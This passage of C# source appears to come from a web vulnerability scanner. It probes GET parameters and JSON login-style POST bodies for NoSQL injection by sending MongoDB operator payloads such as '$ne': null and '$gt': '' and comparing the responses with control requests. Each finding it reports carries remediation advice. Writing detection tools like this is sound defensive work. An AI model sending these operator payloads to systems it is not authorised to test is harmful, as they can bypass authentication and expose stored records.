                            AffectedPath = url, HttpMethod = "GET", VulnerableParameter = paramName,
                            Evidence = $"Payload '{paramName}[{op}]={val}' triggered '{errSig}'.",
                            Remediation = "Validate and coerce input types strictly (reject nested objects/operators like $ne/$gt). Use parameterized ODM queries.",
                            CvssScore = 9.4, CweId = "CWE-943", Confidence = 0.9
                        };
                    }

                    // 2. Auth bypass via GET operator
                    if ((ctrlStatus == 401 || ctrlStatus == 403) && eqStatus != 200 && opStatus == 200 &&
                        !opLower.Contains("unauthorized") && !opLower.Contains("forbidden"))
                    {
                        return new VulnerabilityReport
                        {
                            Id = Interlocked.Increment(ref _findingIdCounter),
                            Severity = SeverityLevel.Critical,
                            Category = VulnCategory.NoSqlInjection,
                            Title = $"NoSQL Injection Auth Bypass ({op}) in '{paramName}'",
                            Description = $"Replacing '{paramName}' with query operator '{paramName}[{op}]' bypassed access control ({ctrlStatus} -> 200 OK).",
                            AffectedPath = url, HttpMethod = "GET", VulnerableParameter = paramName,
                            Evidence = $"Control={ctrlStatus}, [$eq]={eqStatus}, [{op}]={opStatus} ({opBody.Length} bytes).",
                            Remediation = "Cast query parameters to primitives (e.g. String(req.query.param)) and strip MongoDB operator keys starting with '$'.",
                            CvssScore = 9.8, CweId = "CWE-943", Confidence = 0.95
                        };
                    }

                    // 3. Operator data extraction (differs significantly from both plain nomatch and falsy [$eq])
                    if (opStatus == 200 && ctrlStatus == 200 && eqStatus == 200 &&
                        !opBody.Equals(eqBody, StringComparison.Ordinal) &&
                        !opBody.Equals(ctrlBody, StringComparison.Ordinal))
                    {
                        double diffEq = Math.Abs(opBody.Length - eqBody.Length) / (double)Math.Max(opBody.Length, 1);
                        double diffCtrl = Math.Abs(opBody.Length - ctrlBody.Length) / (double)Math.Max(opBody.Length, 1);
                        if (diffEq > 0.15 && diffCtrl > 0.15 && opBody.Length > ctrlBody.Length + 20)
                        {
                            return new VulnerabilityReport
                            {
                                Id = Interlocked.Increment(ref _findingIdCounter),
                                Severity = SeverityLevel.Critical,
                                Category = VulnCategory.NoSqlInjection,
                                Title = $"NoSQL Injection (Operator '{op}') in '{paramName}'",
                                Description = $"Mongo/NoSQL query operator '{paramName}[{op}]' altered query logic and returned extra records compared to both plain and '[$eq]' controls.",
                                AffectedPath = url, HttpMethod = "GET", VulnerableParameter = paramName,
                                Evidence = $"Control={ctrlBody.Length}B, [$eq]={eqBody.Length}B, [{op}]={opBody.Length}B.",
                                Remediation = "Cast query parameters to primitives and disallow '$' operator keys in query/body objects.",
                                CvssScore = 9.4, CweId = "CWE-943", Confidence = 0.9
                            };
                        }
                    }
                }
            }
            return null;
        }

        private async Task<VulnerabilityReport?> TestNoSqlJsonPostAsync(string endpoint, CancellationToken ct)
        {
            const string nomatch = "__hkcube_nomatch_9f3a";

            string ctrlJson = $"{{\"username\":\"{nomatch}\",\"password\":\"{nomatch}\",\"email\":\"{nomatch}@invalid.local\",\"q\":\"{nomatch}\"}}";
            using var ctrlContent = new StringContent(ctrlJson, Encoding.UTF8, "application/json");
            using var ctrlResp = await _httpClient.PostRawAsync(endpoint, ctrlContent, ct);
            if (ctrlResp == null) return null;
            int ctrlStatus = (int)ctrlResp.StatusCode;
            if (ctrlStatus == 404 || ctrlStatus == 405) return null;
            string ctrlBody = await ctrlResp.Content.ReadAsStringAsync(ct);
            string ctrlLower = ctrlBody.ToLowerInvariant();

            string eqJson = $"{{\"username\":{{\"$eq\":\"{nomatch}\"}},\"password\":{{\"$eq\":\"{nomatch}\"}},\"email\":{{\"$eq\":\"{nomatch}@invalid.local\"}},\"q\":{{\"$eq\":\"{nomatch}\"}}}}";
            using var eqContent = new StringContent(eqJson, Encoding.UTF8, "application/json");
            using var eqResp = await _httpClient.PostRawAsync(endpoint, eqContent, ct);
            if (eqResp == null) return null;
            int eqStatus = (int)eqResp.StatusCode;
            string eqBody = await eqResp.Content.ReadAsStringAsync(ct);

            var payloads = new[]
            {
                ("$ne", "{\"username\":{\"$ne\":null},\"password\":{\"$ne\":null},\"email\":{\"$ne\":null},\"q\":{\"$ne\":null}}"),
                ("$gt", "{\"username\":{\"$gt\":\"\"},\"password\":{\"$gt\":\"\"},\"email\":{\"$gt\":\"\"},\"q\":{\"$gt\":\"\"}}")
            };

            foreach (var (op, jsonPayload) in payloads)
            {
                using var opContent = new StringContent(jsonPayload, Encoding.UTF8, "application/json");
                using var opResp = await _httpClient.PostRawAsync(endpoint, opContent, ct);
                if (opResp == null) continue;
                int opStatus = (int)opResp.StatusCode;
                string opBody = await opResp.Content.ReadAsStringAsync(ct);
                string opLower = opBody.ToLowerInvariant();

                string? errSig = NoSqlErrorSignatures.FirstOrDefault(s => opLower.Contains(s) && !ctrlLower.Contains(s));
                if (errSig != null)
                {
                    return new VulnerabilityReport
                    {
                        Id = Interlocked.Increment(ref _findingIdCounter),
                        Severity = SeverityLevel.High,
                        Category = VulnCategory.NoSqlInjection,
                        Title = $"NoSQL Injection (JSON Error Disclosure) on {new Uri(endpoint).AbsolutePath}",
                        Description = $"Submitting NoSQL JSON operators ({op}) revealed database error details ('{errSig}').",
                        AffectedPath = endpoint, HttpMethod = "POST", VulnerableParameter = "JSON Body",
                        Evidence = $"Payload {op} -> HTTP {opStatus}, matched '{errSig}'.",
                        Remediation = "Validate JSON request schemas strictly (e.g. Zod/Joi string type enforcement) before passing objects into database queries.",
                        CvssScore = 7.5, CweId = "CWE-943", Confidence = 0.9
                    };
                }

                if ((ctrlStatus == 401 || ctrlStatus == 403) &&
                    (eqStatus == 401 || eqStatus == 403) &&
                    (opStatus == 200 || opStatus == 201) &&
                    !opLower.Contains("unauthorized") && !opLower.Contains("invalid"))
                {
                    return new VulnerabilityReport
                    {
                        Id = Interlocked.Increment(ref _findingIdCounter),
                        Severity = SeverityLevel.Critical,
                        Category = VulnCategory.NoSqlInjection,
                        Title = $"NoSQL Injection Auth Bypass (JSON {op}) on {new Uri(endpoint).AbsolutePath}",
                        Description = $"The JSON endpoint accepted MongoDB/NoSQL operator '{op}' objects instead of scalar strings, bypassing authentication ({ctrlStatus} -> {opStatus}).",
                        AffectedPath = endpoint, HttpMethod = "POST", VulnerableParameter = "JSON Body",
                        Evidence = $"Invalid credentials={ctrlStatus}, $eq={eqStatus}, {op}={opStatus} ({opBody.Length} bytes).",
                        Remediation = "Enforce strict string types on JSON inputs and strip keys beginning with '$' or '.' before database queries.",
                        CvssScore = 9.8, CweId = "CWE-943", Confidence = 0.95
                    };
                }

                if (ctrlStatus == 200 && eqStatus == 200 && opStatus == 200 &&
                    opBody.Length > ctrlBody.Length + 30 &&
                    opBody.Length > eqBody.Length + 30)
                {
                    double diffEq = Math.Abs(opBody.Length - eqBody.Length) / (double)Math.Max(opBody.Length, 1);
                    if (diffEq > 0.25)
                    {
                        return new VulnerabilityReport
                        {
                            Id = Interlocked.Increment(ref _findingIdCounter),
                            Severity = SeverityLevel.Critical,
                            Category = VulnCategory.NoSqlInjection,
                            Title = $"NoSQL Injection Data Extraction (JSON {op}) on {new Uri(endpoint).AbsolutePath}",
                            Description = $"The JSON endpoint evaluated NoSQL operator '{op}', returning extra records compared to both scalar and '$eq' controls.",
                            AffectedPath = endpoint, HttpMethod = "POST", VulnerableParameter = "JSON Body",
                            Evidence = $"Baseline={ctrlBody.Length}B, $eq={eqBody.Length}B, {op}={opBody.Length}B.",
                            Remediation = "Validate all JSON input fields as expected primitive types and reject operator objects.",
                            CvssScore = 9.4, CweId = "CWE-943", Confidence = 0.9
                        };
                    }
                }
            }
            return null;
        }
    }
}